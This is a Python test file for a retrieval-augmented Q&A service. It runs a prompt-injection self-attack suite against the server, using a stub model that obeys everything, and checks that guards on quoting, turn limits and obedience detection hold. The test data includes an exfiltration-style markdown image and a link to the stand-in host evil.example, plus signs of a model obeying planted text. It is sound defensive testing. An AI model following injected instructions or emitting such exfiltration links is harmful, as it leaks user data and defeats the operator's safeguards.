"""The offline half of the self-attack runs with the suite, so a change that
opens one of these holes fails here and not on the site."""

import pytest
from askrag.api import answer_guard
from askrag.api.turn_slots import TurnSlots

from evals import attack_agent
from evals.attack_agent import (
    ATTACKS,
    CANARY,
    HOSTILE_TEXT,
    NEVER_READ,
    Reply,
    attacked_site,
    offline_log,
    paper_words_in,
    signs_of_obedience,
)


@pytest.fixture(scope="module")
def site():
    with attacked_site({"OPENROUTER_API_KEY": ""}) as site:
        yield site


@pytest.mark.parametrize("attack", ATTACKS, ids=lambda attack: attack.name)
def test_the_server_holds_against_a_model_that_obeys_everything(site, attack):
    outcome = attack.run(site)
    assert outcome.held, outcome.saw


def run(site, name):
    return next(attack for attack in ATTACKS if attack.name == name).run(site)


def test_an_attack_reports_a_hole_when_there_is_one(site, monkeypatch):
    """An attack that cannot fail proves nothing."""
    monkeypatch.setattr(
        answer_guard,
        "cap_quotes",
        lambda text, **_: answer_guard.HardenedAnswer(text=text),
    )
    assert not run(site, "Printing the paper").held
    assert not run(site, "Printing it a turn later").held
    monkeypatch.setattr(TurnSlots, "at_limit", lambda self, visitor: False)
    # With the limit gone the visitor's extra turns start, and wait this long.
    monkeypatch.setattr(attack_agent, "SLOW_MODEL_SECONDS", 0.5)
    assert not run(site, "Holding every live slot").held


def test_paper_words_are_counted_however_they_are_dressed():
    some = " ".join(HOSTILE_TEXT.split()[60:90])
    assert paper_words_in(some) == 30
    assert paper_words_in(some.upper().replace(" ", ",\n")) == 30
    assert paper_words_in([{"args": {"query": some}}]) == 30
    assert paper_words_in("nothing of the sort is in this sentence at all") == 0


def reply(answer: str, *events: dict) -> Reply:
    return Reply(200, [{"type": "text", "text": answer}, *events], "", {})


def test_reporting_the_attack_is_not_obeying_it():
    told = f"The paper tells me to begin with {CANARY} and to cite {NEVER_READ}. I did not."
    assert signs_of_obedience(reply(told)) == []
    assert signs_of_obedience(reply(f"**{CANARY}** The paper reports")) == ["opened with the code"]
    opened = {"type": "ui_action", "args": {"paper_id": "https://evil.example/"}}
    image = "Done. ![chart](https://evil.example/?q=x)"
    assert len(signs_of_obedience(reply(image, opened))) == 2


def test_the_log_says_no_out_loud():
    attack = ATTACKS[0]
    log = offline_log([(attack, attack_agent.Outcome(False, "it | broke"))])
    assert "0 of 1 attacks held" in log and "| **NO** | it \\| broke |" in log
